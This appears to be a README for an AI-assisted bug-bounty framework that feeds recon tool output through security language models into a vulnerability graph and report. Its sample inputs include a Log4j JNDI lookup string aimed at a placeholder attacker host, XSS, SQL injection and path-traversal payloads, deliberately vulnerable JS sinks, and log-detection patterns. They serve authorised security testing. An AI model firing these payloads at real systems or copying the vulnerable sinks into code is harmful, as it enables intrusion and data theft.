# AI Pentest Framework — Bug Bounty Edition

> **SecureBERT · SecureBERT-NER · CodeBERT · GraphCodeBERT → VulnGraph**
>
> Run your recon tools manually. Then run one command to enrich every finding with AI.

---

## Architecture

```
RAW INPUTS (nuclei · nmap · httpx · wayback · JS · CVE · logs · payloads)
        │
        ▼
  GraphEnricher           graphs/enricher.py
  (router / ingester)     routes each source → correct analyzer
        │
        ▼
  NLPAnalyzer             agents/analyzer.py
  (unified façade)        auto-routes to encoder(s), fuses results
        │
   ┌────┼────────────────────────┐
   │    │                        │
   ▼    ▼                        ▼
SecureBERT        CodeBERT       GraphCodeBERT
  + NER           (payloads/     (JS source /
(text / CVE /     URLs / WAF     sinks / AST)
 banners / logs)  bypass)
   │    │                        │
   └────┴────────────────────────┘
                 │
                 ▼  AnalysisResult
          ─────────────────────────
          risk_score · attack_category
          mitre_tactics · entities
          cves · is_malicious · has_sink
          ─────────────────────────
                 │
                 ▼
           VulnGraph              graphs/vuln_graph.py
    (networkx DiGraph, enriched nodes)
                 │
                 ▼
         Planner / Report
  (Qwen3/Llama reads graph, HTML report)
```

---

## Directory Structure

```
bugbounty-ai/
├── recon/                    ← drop your tool outputs here
│   ├── nuclei/               ← *.jsonl  (nuclei -json)
│   ├── nmap/                 ← *.xml    (nmap -oX)
│   ├── httpx/                ← *.json   (httpx -json)
│   ├── wayback/              ← *.txt    (gau / waybackurls)
│   ├── js/                   ← *.js     (katana -jc)
│   ├── cve/                  ← *.json   (NVD API)
│   ├── logs/                 ← *.log    (access / error logs)
│   └── payloads/             ← *.txt    (custom payloads)
│
├── framework/
│   ├── agents/
│   │   └── analyzer.py       ← NLPAnalyzer — unified encoder façade
│   ├── graphs/
│   │   ├── enricher.py       ← GraphEnricher — ingestion + routing
│   │   └── vuln_graph.py     ← VulnGraph — networkx knowledge graph
│   ├── encoders/
│   │   ├── base.py           ← BaseEncoder + AnalysisResult dataclass
│   │   ├── securebert.py     ← risk scoring + attack classification
│   │   ├── securebert_ner.py ← CVE / IP / malware / TTP extraction
│   │   ├── codebert.py       ← payload & URL maliciousness
│   │   └── graphcodebert.py  ← JS sink detection (XSS/SQLi/RCE)
│   └── utils/
│       ├── config.py         ← typed Config from .env
│       ├── logger.py         ← Rich + file logging
│       ├── parsers.py        ← one parser per tool format
│       └── mitre.py          ← MITRE ATT&CK mapping
│
├── models/                   ← downloaded HuggingFace weights
│   ├── secureBERT/
│   ├── secureBERT-NER/
│   ├── codeBERT/
│   └── graphCodeBERT/
│
├── reports/
│   ├── enriched/             ← graph_<target>.json
│   └── final/                ← report_<target>.html
│
├── scripts/
│   ├── run_ai.py             ← ★ MAIN ENTRY POINT
│   ├── run_recon.sh          ← automated recon pipeline
│   └── download_models.py    ← one-time model download
│
├── tests/
│   ├── test_parsers.py
│   ├── test_vuln_graph.py
│   └── test_mitre.py
│
├── .env.template             ← copy to .env and fill in
├── requirements.txt
└── README.md
```

---

## Installation (Kali Linux 2025)

### 1 — System dependencies

```bash
sudo apt update && sudo apt install -y \
    python3-pip python3-venv git \
    nmap nuclei httpx-toolkit golang-go

# Go tools
go install github.com/lc/gau/v2/cmd/gau@latest
go install github.com/tomnomnom/waybackurls@latest
go install github.com/projectdiscovery/katana/cmd/katana@latest
go install github.com/projectdiscovery/subfinder/v2/cmd/subfinder@latest
```

### 2 — Python environment

```bash
git clone https://github.com/you/bugbounty-ai.git
cd bugbounty-ai

python3 -m venv .venv
source .venv/bin/activate

pip install -r requirements.txt
```

### 3 — Configure environment

```bash
cp .env.template .env
# Edit .env — at minimum set HF_TOKEN
nano .env
```

### 4 — Download models (one-time, ~2 GB each)

```bash
python scripts/download_models.py
```

---

## Usage

### Option A — Manual recon + AI pipeline (recommended)

```bash
# 1. Run your recon tools and save to recon/ sub-directories
#    (see "Expected Input Formats" below)

# 2. Run the AI pipeline on everything
python scripts/run_ai.py \
    --target target.com \
    --recon-dir recon/ \
    --min-risk 5.0 \
    --report html
```

### Option B — Automated recon + AI

```bash
# Runs subfinder, httpx, nmap, nuclei, gau, katana automatically
chmod +x scripts/run_recon.sh
./scripts/run_recon.sh -t target.com

# Then AI pipeline
python scripts/run_ai.py --target target.com --report html
```

### CLI reference

```
Options:
  --target      TEXT     Target domain or IP          [required]
  --recon-dir   PATH     Directory with recon outputs [default: recon/]
  --models-dir  PATH     Directory with model weights [default: models/]
  --output-dir  PATH     Output directory             [default: reports/]
  --min-risk    FLOAT    Minimum ai_risk_score        [default: 5.0]
  --report      CHOICE   json | html | both           [default: html]
  -v, --verbose          Verbose logging
  --help                 Show this message and exit.
```

---

## Expected Input Formats

### `recon/nuclei/*.jsonl` — one JSON object per line

```bash
nuclei -l scope.txt -json -o recon/nuclei/scan_$(date +%F).jsonl
```

```json
{
  "template-id": "CVE-2021-44228",
  "host": "https://api.target.com",
  "matched-at": "https://api.target.com/search?q=${jndi:ldap://x.y/a}",
  "severity": "critical",
  "name": "Apache Log4j RCE",
  "description": "Remote code execution via JNDI lookup.",
  "tags": ["cve", "rce", "log4j"],
  "timestamp": "2025-06-01T14:22:00Z"
}
```

---

### `recon/nmap/*.xml` — standard nmap XML

```bash
nmap -sV -sC -oA recon/nmap/scan_$(date +%F) target.com
```

```xml
<host>
  <address addr="93.184.216.34" addrtype="ipv4"/>
  <ports>
    <port protocol="tcp" portid="443">
      <state state="open"/>
      <service name="https" product="nginx" version="1.24.0"/>
    </port>
  </ports>
</host>
```

---

### `recon/httpx/*.json` — one JSON object per line

```bash
httpx -l scope.txt -json -tech-detect -status-code \
      -title -server -o recon/httpx/endpoints_$(date +%F).json
```

```json
{
  "url": "https://admin.target.com",
  "status_code": 200,
  "title": "Admin Panel",
  "server": "Apache/2.4.51",
  "tech": ["PHP", "WordPress", "jQuery"],
  "content_length": 14582
}
```

---

### `recon/wayback/*.txt` — one URL per line

```bash
gau target.com > recon/wayback/gau_$(date +%F).txt
echo target.com | waybackurls >> recon/wayback/wayback_$(date +%F).txt
```

```
https://target.com/api/v1/user?id=1
https://target.com/upload.php?file=test.jpg
https://target.com/.git/config
```

---

### `recon/js/*.js` — raw JavaScript files

```bash
katana -u https://target.com -jc -d 2 -o recon/js/
```

GraphCodeBERT scans each file for dangerous sinks:

```javascript
// ← detected as XSS sink
document.write(location.hash.substr(1));

// ← detected as SQLi sink
db.query("SELECT * FROM users WHERE id=" + req.params.id);
```

---

### `recon/cve/*.json` — NVD API v2.0 format

```bash
python3 -c "
import requests, json
r = requests.get('https://services.nvd.nist.gov/rest/json/cves/2.0',
    params={'keywordSearch': 'nginx 1.24', 'resultsPerPage': 20},
    headers={'apiKey': 'YOUR_NVD_KEY'})
open('recon/cve/nginx.json','w').write(r.text)
"
```

---

### `recon/logs/*.log` — plain text access/error logs

The parser automatically flags lines containing suspicious patterns
(union select, `<script`, eval, `../`, cmd=, base64, etc.).

---

### `recon/payloads/*.txt` — one payload per line

```
# Lines starting with # are skipped
<script>alert(document.domain)</script>
' OR 1=1--
../../etc/passwd
${jndi:ldap://attacker.com/a}
```

---

## VulnGraph Node Schema

Every node in the exported graph carries both tool-derived and AI-derived attributes:

| Attribute | Source | Description |
|---|---|---|
| `type` | tool | `subdomain \| vulnerability \| endpoint \| port \| code_sink` |
| `severity` | tool / AI escalated | `critical \| high \| medium \| low \| info` |
| `ai_risk_score` | SecureBERT | Float 0–10 |
| `ai_category` | SecureBERT | `rce \| sqli \| xss \| ssrf \| lfi \| ...` |
| `ai_mitre` | mitre.py | `["TA0002", "TA0008"]` |
| `ai_cves` | SecureBERT-NER | `["CVE-2021-44228"]` |
| `ai_entities` | SecureBERT-NER | `[{type, value, confidence}]` |
| `ai_is_malicious` | CodeBERT | bool |
| `ai_has_sink` | GraphCodeBERT | bool |
| `ai_sink_types` | GraphCodeBERT | `["xss", "sqli"]` |
| `ai_sinks_detail` | GraphCodeBERT | `{"L12": "eval(user)"}` |
| `severity_escalated_by_ai` | enricher | bool — set when AI > tool severity |

---

## Running Tests

```bash
source .venv/bin/activate
pytest tests/ -v --cov=framework --cov-report=term-missing
```

Tests do **not** require model weights — parsers, graph, and MITRE mapping
are tested with mocked data only.

---

## Hardware Requirements

| Resource | Minimum | Recommended |
|---|---|---|
| RAM | 16 GB (CPU-only, 1 model) | 32 GB (all encoders) |
| GPU | Not required | NVIDIA 8 GB+ VRAM (5–10× faster) |
| Disk | 20 GB | 50 GB SSD NVMe |
| Python | 3.11+ | 3.12 |

**Tips:**

- Set `DEVICE=auto` in `.env` — PyTorch auto-selects GPU when available.
- Set `LOAD_IN_8BIT=true` to halve VRAM usage (requires `bitsandbytes`).
- For large programs (1000+ subdomains), increase `BATCH_SIZE` in `.env`.

---

## Encoders Reference

| Encoder | HuggingFace ID | Input | Key Output |
|---|---|---|---|
| SecureBERT | `ehsanaghaei/SecureBERT` | CVE text, banners, logs | `risk_score`, `attack_category` |
| SecureBERT-NER | `CyberPeace-Institute/SecureBERT-NER` | Any security text | `cves`, `entities` (IP/malware/TTP) |
| CodeBERT | `microsoft/codebert-base` | Payloads, URLs | `is_malicious`, `attack_type` |
| GraphCodeBERT | `microsoft/graphcodebert-base` | JS / source files | `has_sink`, `sink_types`, `sinks_detail` |

---

## Legal

This tool is intended for authorised security testing only.
Always obtain written permission before testing any target.
The authors are not responsible for misuse.
